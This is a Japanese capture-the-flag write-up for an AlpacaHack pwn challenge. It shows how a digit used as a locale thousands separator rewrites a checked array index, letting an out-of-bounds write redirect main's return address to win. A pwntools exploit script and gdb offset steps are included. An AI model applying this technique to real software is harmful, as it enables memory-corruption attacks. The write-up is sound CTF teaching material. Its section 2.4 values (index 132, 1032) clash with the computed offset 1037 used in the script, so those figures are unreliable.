# ■ Writeup::s,epa,rat,ors
[s,epa,rat,ors - AlpacaHack](https://alpacahack.com/daily/challenges/s-epa-rat-ors)

# 1. Abstract
- `index -> index_s (== localed index) -> index` の流れで最終的な `index` の値は変化する可能性がある.
- `LC_NUMERIC::thousands_sep` に `[0-9]` を指定すると, `sscanf()` 側の処で数字と区切り文字を判別できなくなり, `index` の値が書き換わる.
- 以上のプリミティブから, exploitを構築する.

`solve.py`:
```Python
from pwn import *

elf = ELF('./chal')

_, HOST, PORT = 'nc localhost 1337'.split()
io = remote(HOST, PORT)

win = elf.sym['win']
log.info(f'win@{hex(win)} ({win})') # 0x401296 (4199062)

io.sendlineafter(b'decimal_point> ', b'.')
io.sendlineafter(b'thousands_sep> ', b'0')
io.sendlineafter(b'grouping> ', b'2;99')
io.sendlineafter(b'index: ', b'137') # 1037
io.sendlineafter(b'value: ', str(win).replace('0', '').encode()) # 419962

print(io.recvall().decode())
```

# 2. Explanation
## 2.1. localeによる区切り文字

`server.py`:
```Python
	...
53	LC_NUMERIC
54	decimal_point   {decimal_point}
55	thousands_sep   {thousands_sep}
56	grouping        {grouping}
57	END LC_NUMERIC
	...
87	
88	decimal_point = input("decimal_point> ")
89	thousands_sep = input("thousands_sep> ")
90	grouping = input("grouping> ")
91	
92	assert len(decimal_point) == 1
93	assert len(thousands_sep) == 1
94	assert re.fullmatch(r"[-0-9;]+", grouping)
	...
```

`server.py` を見ると, `LC_NUMERIC` に任意の区切り文字と挿入位置を指定できることがわかる. 例えば, 
区切り文字には `[0-9]` を指定することもできる.

これを活用して, `index` に対する境界チェックをバイパスできる.

```C
42	  if (index >= N) {
43	    printf("too large index: %zu\n", index);
44	    fflush(stdout);
45	    return 1;
46	  }
47	
	...
51	  snprintf(index_s, sizeof index_s, "%'zu", index);
52	  snprintf(value_s, sizeof value_s, "%'ld", value);
	...
57	
58	  // Parse the formatted strings back into integers.
59	  sscanf(index_s, "%'zu", &index);
60	  sscanf(value_s, "%'ld", &value);
61	
62	  // Safe to assign `value` to `a[inedx]`: `index < N` is already checked,
63	  // and `size_t` guarantees `index >= 0`. :)
64	  printf("debug: a[%zu] = %ld\n", index, value);
65	  fflush(stdout);
66	  a[index] = value;
```

例えば

- `decimal_point`: `.`
- `thousands_sep`: `3`
- `grouping`: `3;2`
- `index`: `1023`

の条件のとき, `index` に対する処理は

1. 42行目のif文を通過
2. 51..60行の処理で `index` の値は `13023` となる
3. `index` が変わってからは境界チェックが行われていないので, `a[index] = value` でBOFが起こる.

ので, AAWによって `main` returnアドレスを `win` アドレスに書き換えてフラグを取得できる.

## 2.2. offset
区切り文字の変更のプリミティブからAAWできる事がわかったが, `a[]` から `main` returnアドレスまでのoffsetを知る必要がある.

求め方はさまざまだが, 例えば以下のように求める事ができる.

```sh
$ gcc -g -o ./chal-dbg ./main.c -fno-pie -no-pie
$ gef -q ./chal-dbg
gef➤  b *main+639
Breakpoint 1 at 0x4014e5: file main.c, line 67.
gef➤  r
gef➤  p/u ((long)$rsp - (long)&a) / 8
$1 = 1037
```

`1037` とわかった.

## 2.3. `win` アドレス

```sh
$ nm ./chal | grep win
0000000000401296 T win
```

より `win@0x401296` とわかる. ( `0x401296 == 4199062` )

## 2.4. exploitの構築
材料は揃ったので, これらをうまく組み合わせて, 最終的に

```C
66	  a[1037] = 0x401296; // (4199062)
```

を実行させたい.

`1032` と `4199062` に着目すると, 下から3桁目の `0` が共通していることがわかる. 

そこで,

- `index`: `132`
- `value`: `419962`
- `grouping` に `2;99` のような, 下から2桁の位置だけに区切りを置くようにする
- 区切り文字に `'0'` を指定

とすると, 最終的な `index`, `value` の値はそれぞれ `1032`, `4199062` となる.

よって, exploitでそれぞれに渡すべき値の例は

- `decimal_point`: `.`
- `thousands_sep`: `0`
- `grouping`: `2;99`
- `index`: `132`
- `value`: `419962`